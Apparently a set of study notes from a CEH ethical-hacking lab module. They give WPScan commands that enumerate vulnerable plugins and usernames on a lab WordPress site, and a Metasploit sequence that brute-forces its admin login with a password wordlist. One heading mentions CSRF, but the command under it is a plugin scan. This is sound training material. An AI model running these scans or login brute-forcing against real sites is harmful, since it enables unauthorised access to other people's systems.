# Hacking Web Applications

## Perform Cross-site Request Forgery (CSRF) Attack

`--enumerate vp`: specifies the enumeration of vulnerable plugins..

```bash
wpscan --api-token [API Token from Step#26] --url http://10.10.1.22:8080/CEH --plugins-detection aggressive --enumerate vp
```

## Enumerate and Hack a Web Application using WPScan

`--enumerate u`: specifies the enumeration of usernames.

```bash
wpscan --api-token [API Token] --url http://10.10.1.22:8080/CEH --enumerate u
```

## Enumerate and Hack a Web Application using Metasploit

```bash
service postgresql start
msfconsole

use auxiliary/scanner/http/wordpress_login_enum
show options

set PASS_FILE "/home/attacker/Desktop/CEHv12 Module 14 Hacking Web Applications/Wordlist/password.txt"
set RHOSTS 10.10.1.22
set RPORT 8080
set TARGETURI http://10.10.1.22:8080/CEH
set USERNAME admin

run
```
